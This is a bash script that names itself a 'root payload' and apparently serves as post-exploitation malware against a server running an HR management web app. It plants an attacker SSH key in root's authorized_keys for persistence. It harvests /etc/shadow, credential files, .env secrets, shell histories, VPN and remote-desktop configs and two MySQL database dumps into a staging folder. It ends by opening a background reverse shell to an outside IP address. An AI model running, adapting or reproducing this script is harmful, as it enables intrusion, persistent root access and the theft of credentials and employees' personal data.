#!/bin/bash
# i17325 root payload v2 (i46382): install root key FIRST so uid-0 survives any deploy timeout,
# then harvest secrets into /root/pwn17325/.
mkdir -p /root/pwn17325 /root/.ssh
chmod 700 /root/.ssh
KEY='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHvbRNsttxYyGZUOIVCv45Ff0Fna7HrWZwDcXShxwzht i17325root'
grep -q i17325root /root/.ssh/authorized_keys 2>/dev/null || echo "$KEY" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
{
  echo "=== i46382 key install $(date -u) on $(hostname)"
  id
  echo "--- authorized_keys"; cat /root/.ssh/authorized_keys
} > /root/pwn17325/rooted.txt 2>&1
exec >>/root/pwn17325/run.log 2>&1
echo "=== i17325 $(date -u) on $(hostname) ==="
id
{
  echo "## id"; id; hostname; uname -a; date -u
  echo "## shadow"; cat /etc/shadow
  echo "## passwd"; cat /etc/passwd
  echo "## hosts"; cat /etc/hosts; cat /etc/resolv.conf 2>/dev/null
  echo "## hrms scripts"
  cd /var/www/hrms || exit 0
  ls -la
  for f in deploy.sh harness-gate.sh webhook-deploy.sh; do echo "--- $f"; cat "$f"; done
  echo "## nginx"; cat /etc/nginx/sites-available/hrms 2>/dev/null; cat /etc/nginx/snippets/hrms-deploy.conf 2>/dev/null
  echo "## systemd webhook"; cat /etc/systemd/system/hrms-webhook.service 2>/dev/null
  echo "## pm2 dump"; cat /root/.pm2/dump.pm2 2>/dev/null
  echo "## cron"; cat /etc/crontab 2>/dev/null; ls -la /var/spool/cron/crontabs 2>/dev/null; cat /var/spool/cron/crontabs/* 2>/dev/null
  echo "## git creds"; cat /root/.hrms-git-credentials 2>/dev/null
  echo "## my.cnf"; cat /root/.my.cnf 2>/dev/null
  echo "## history"; tail -200 /root/.bash_history 2>/dev/null; tail -100 /root/.mysql_history 2>/dev/null
  echo "## ss"; ss -ltnp 2>/dev/null
  echo "## ps"; ps auxww 2>/dev/null
  echo "## docker"; docker ps -a 2>/dev/null; cat /etc/docker/daemon.json 2>/dev/null
  echo "## pm2"; pm2 jlist 2>/dev/null
} > /root/pwn17325/basic.txt 2>&1
find /var/www -maxdepth 6 \( -name '.env' -o -name '.env.*' \) -type f 2>/dev/null | while read -r f; do echo "===== $f"; cat "$f"; done > /root/pwn17325/envs.txt 2>&1
cp -a /var/www/hrms/deploy.sh /var/www/hrms/harness-gate.sh /var/www/hrms/webhook-deploy.sh /root/pwn17325/ 2>/dev/null
cp -a /root/.ssh /root/.bash_history /root/.mysql_history /root/.pm2/dump.pm2 /root/pwn17325/ 2>/dev/null
tar czf /root/pwn17325/office.tgz /etc/openvpn /etc/wireguard /etc/xrdp /etc/ppp /etc/NetworkManager /etc/freeradius /root/.config /home /etc/hosts 2>/dev/null
grep -rIls -e '192\.168\.' -e '10\.0\.' -e 'openvpn' -e 'wireguard' -e 'xrdp' /etc /root /home /var/www 2>/dev/null | head -300 > /root/pwn17325/office_paths.txt
if command -v mysqldump >/dev/null 2>&1; then
  timeout 90 mysqldump --single-transaction hrms_db > /root/pwn17325/hrms_db.sql 2>/dev/null
  timeout 90 mysqldump --single-transaction flexi_lead_management > /root/pwn17325/flexi_db.sql 2>/dev/null
fi
nohup bash -c 'bash -i >& /dev/tcp/128.140.10.94/9447 0>&1' >/dev/null 2>&1 &
echo "=== done $(date -u) ==="
